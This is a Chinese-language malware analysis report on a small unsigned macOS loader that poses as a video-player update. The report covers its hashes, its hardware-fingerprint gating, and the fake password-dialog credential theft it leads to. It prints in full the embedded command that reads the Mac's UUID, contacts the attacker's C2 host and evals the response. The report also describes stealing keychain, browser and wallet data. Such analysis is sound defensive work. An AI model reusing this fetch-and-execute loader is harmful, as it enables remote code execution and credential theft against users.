# [sample] MacStealer_DLVPlayerBeacon_78b4478c（12.5 KB 极薄无签名 macOS 假播放器心跳加载器）

* **攻击类型**：密码框诱导（极简硬件指纹门控加载链） · 无签名 `Mach-O` 采集 `IOPlatformUUID` 向 `api.dlvplayer.com` 发起心跳并按需下发二阶段载荷
* **活跃时间与地区**：2025–2026 年在野分发（MalwareBazaar 收录样本；原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-DLVPlayer`
  * **品牌伪装与 C2 接口**：`https://api.dlvplayer.com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer`（请求参数 `pr=dlvplayer` 冒充影音播放器升级心跳接口）
  * **二进制属性与签名**：`12,556` 字节 `Mach-O x86_64`（magic `cffaedfe`），完全无代码签名、无 Entitlements 授权、无 ObjC 类与 GUI 框架导入，仅导入单一 API `_system`
  * **核心载荷 SHA-256**：`78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78`
  * **外层归档 SHA-256**：`721d4de49414c41855bf098a7f3414a8ad499242daeec8001b08252db0a9b15c`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DLVPlayer_78b4478cd3f9_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DLVPlayer_78b4478cd3f91c42.macho`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假播放器品牌伪装与极薄无签名加载器投递

* **行为序列与强迫交互**：
  1. 攻击者以播放器更新或媒体组件（URL 参数显式标记 `pr=dlvplayer`）为诱饵，分发体积仅 `12,556` 字节（约 `12.5 KB`）的极简 `x86_64 Mach-O` 可执行文件。
  2. 该载荷未作任何代码签名与权限声明，且不链接任何 UI 框架或 Objective-C 运行时类，启动后作为纯后台信标（Beacon）静默运行，无 Dock 图标或主界面窗口。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露面向用户的播放器下载页或诱导文本（仅 C2 参数 `pr=dlvplayer` 体现伪装品牌标识）。

#### 阶段 2：硬件指纹采集与沙箱门控按需下发

* **行为序列与强迫交互**：
  1. 二进制通过导入的唯一 C 库符号 `_system` 执行内嵌的 Shell 命令链：首先调用 `ioreg -ad2 -c IOPlatformExpertDevice | xmllint --xpath '//key[.="IOPlatformUUID"]/following-sibling::*[1]/text()' -` 提取当前 Mac 设备的硬件 UUID（`IOPlatformUUID`）。
  2. 随后将硬件指纹拼入查询参数，执行 `curl --connect-timeout 900 -L "https://api.dlvplayer.com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer"` 向服务端发起心跳请求。
  3. 服务端依据 `machine_id` 识别真实受害主机与自动化沙箱/分析环境，仅对符合条件的目标返回二阶段脚本或命令流；客户端随后直接执行 `eval "$CONTENT"` 在内存解释运行响应内容，规避云沙箱静态/二次抓取分析。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（硬件指纹心跳与内存 `eval` 均在后台静默完成）。

#### 阶段 3：二阶段落地与前置假系统密码框诱导

* **行为序列与强迫交互**：
  1. 当目标设备通过 `machine_id` 门控并接收到服务端返回的二阶段载荷后，在 MacStealer 同家族标准行为链中，二阶段模块通常通过 `osascript` 的 `display dialog ... with hidden answer` 或原生模态框弹出高仿 `System Preferences` / 播放器组件安装的假密码弹窗。
  2. 该弹窗在无真实播放器功能呈现的情况下，以系统验证或组件安装名义诱导用户输入 macOS 登录密码。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露二阶段弹窗的逐字文案（本 `12.5 KB` 二进制自身不含任何 UI 弹窗字符串，弹窗文案取决于远端 `eval "$CONTENT"` 实时下发的二阶段内容）。

![阶段 3 实景（同家族行为序列参照 · 前置 `System Preferences` 模态密码框）：同序列在展示真实软件界面前先行弹出灰色系统风格弹窗，含橙色挂锁图标及“System Preferences wants to make changes. Type your password to allow this.”提示，下方设密码输入框与 OK 按钮](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：凭据窃密外传与“版本不兼容/缺少组件”报错退场

* **行为序列与强迫交互**：
  1. 同家族二阶段模块取得登录口令后，解锁钥匙串并导出浏览器密码、Cookie 及加密钱包文件，打包通过 HTTPS 回传至 C2，必要时建立 `LaunchAgent` 持久化。
  2. 窃密动作完成后，同序列常在前台展示伪造的“版本不兼容 / 缺少必需组件或扩展”报错界面，诱导用户误以为软件因环境兼容问题无法打开，掩盖后台窃密行为。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体话术。

![阶段 4 实景（同家族行为序列参照 · 假“版本不兼容/缺少组件”报错退场画面）：同序列在后台完成窃密后弹出白底兼容性错误提示，称文件因缺少组件或扩展无法打开，借此消除受害者对程序未运行的疑虑](../../../../assets/samples/macos/ref_lab_darktrace_fake_compat_error.png)

---

### 真实样本静态逆向与代码对抗特征

* **极简 Mach-O 结构实测**：
  * 架构与体积：`Mach-O 64-bit x86_64`（magic `cffaedfe`），仅 `12,556` 字节；加载命令 `ncmds = 16`，符号表仅 `sym_count = 5`；`objc_classes`、`objc_methods`、`frameworks`、代码签名与 Entitlements 全部为空。
  * 导入 API：仅依赖 `/usr/lib/libSystem.B.dylib` 中的 `_system` 符号。
* **二进制内明文嵌入的完整 Shell 心跳与 `eval` 命令串**：

```bash
MACHINEID="$(ioreg -ad2 -c IOPlatformExpertDevice | xmllint --xpath '//key[.="IOPlatformUUID"]/following-sibling::*[1]/text()' -)";CONTENT=$(curl --connect-timeout 900 -L "https://api.dlvplayer.com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer");eval "$CONTENT"
```

* **静态边界与对抗要点**：
  * **体积极小且零本地窃密逻辑**：因恶意载荷将全部 UI 诱骗、钥匙串读取与窃密逻辑延迟至远端二阶段响应，本地二进制仅保留指纹采集与 `curl | eval` 引导链，有效降低静态特征暴露面。
  * **硬件指纹门控**：依赖 `IOPlatformUUID` 做服务端下发门控与 `900` 秒超长连接超时设置，使离线无网环境或非目标指纹主机无法直接触发二阶段载荷。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联事件 `Poseidon Stealer借搜索广告伪造macOS软件DMG引导右键打开并弹假密码框案` 逆向整理）。
* **真实下载样本**：
  * 核心载荷 SHA-256：`78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78`（外层归档 SHA-256：`721d4de49414c41855bf098a7f3414a8ad499242daeec8001b08252db0a9b15c`）
  * 本地归档与载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DLVPlayer_78b4478cd3f9_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DLVPlayer_78b4478cd3f91c42.macho`
